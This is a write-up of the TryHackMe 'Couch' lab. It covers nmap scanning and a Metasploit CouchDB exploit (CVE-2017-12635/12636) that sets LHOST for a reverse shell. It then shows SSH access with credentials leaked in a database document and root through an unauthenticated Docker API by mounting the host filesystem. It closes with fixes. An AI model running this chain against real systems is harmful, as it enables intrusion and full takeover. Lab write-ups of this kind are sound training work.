TryHackMe - Couch - Full Writeup
Part 1: GitHub README
TryHackMe - Couch
Difficulty: Easy | OS: Linux
Type: Network / Service Exploitation - Not Web

Overview
Couch is a Linux machine that simulates a real-world misconfigured service.
The full chain is:

Enumeration -> CouchDB RCE -> couchdb user -> atena user -> Docker API -> root

1. Enumeration
nmap -sV -A -p- 10.10.112.211
Result:

22/tcp - OpenSSH 7.2p2
5984/tcp - CouchDB 1.6.1 (Erlang OTP/18)
Port 5984 is the key. It hosts the CouchDB Fauxton UI at /_utils/.

2. Initial Access - CouchDB RCE
CouchDB 1.6.1 is vulnerable to:

CVE-2017-12635 - Authorization Bypass (create admin user via duplicate JSON keys)
CVE-2017-12636 - Remote Code Execution (execute shell commands as admin)
Exploit-DB: 45019

I used Metasploit:

msfconsole
use exploit/linux/http/apache_couchdb_cmd_exec
set RHOSTS 10.10.112.211
set LHOST 192.168.154.142
run
This gave me a shell as couchdb user.

3. Enumeration as couchdb
id
# uid=110(couchdb) gid=117(couchdb) groups=117(couchdb)

sudo -l
# Asked for couchdb password - couchdb is a service account with no password, dead end.

find / -perm -u=s -type f 2>/dev/null
# Only standard SUID binaries, no custom binary.

cat /etc/crontab
cat /etc/cron.d/*
# Only standard system crons.
SUID and Cron were clean. The path was not there.

4. Lateral Movement - atena
By enumerating the CouchDB databases in /_utils/, I found a database with a document containing a field passwordbackup.

It contained credentials for user atena in format atena:[REDACTED].

ssh atena@10.10.112.211
cat ~/user.txt
# THM{[REDACTED]}
Lesson: Sensitive data should never be stored in a database document.

5. Privilege Escalation - Docker API
As atena, I found Docker API exposed without authentication on localhost:

docker -H 127.0.0.1:2375 run --rm -it --privileged --net=host -v /:/mnt alpine
What this does:

-H 127.0.0.1:2375 - Talk to the Docker daemon on port 2375
--privileged - Give full privileges inside the container
-v /:/mnt - Mount the host root filesystem / inside the container at /mnt
alpine - Lightweight image to run
Inside the container:

whoami
# root

cat /mnt/root/root.txt
# THM{[REDACTED]}
Because the Docker daemon runs as root, anyone who can talk to it without auth can become root by mounting the host filesystem.

Root Cause & Fix
Update CouchDB to 1.7.1+ / 2.1.1+ and fix CVE-2017-12635 / 12636
Never store passwords in DB documents
Never expose Docker API on 2375 without TLS + Auth. Bind it to a socket, not TCP, or protect it with TLS certificates.

Tools Used
Nmap, Metasploit, CouchDB Fauxton, SSH, Docker
